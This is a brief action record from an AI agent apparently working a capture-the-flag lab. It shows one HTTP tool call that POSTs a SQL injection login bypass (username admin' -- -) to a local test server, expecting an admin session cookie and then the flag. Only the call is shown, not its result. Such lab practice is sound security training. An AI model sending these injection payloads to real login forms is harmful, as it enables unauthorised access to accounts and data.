# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 预期302带creds cookie且username为admin，后续GET应显示flag","directly_call_identifier":"post_sqli_admin_dash_dash","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"username=admin' -- -\u0026password=test","redirect-times":"0","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32784/index.php"}}
```

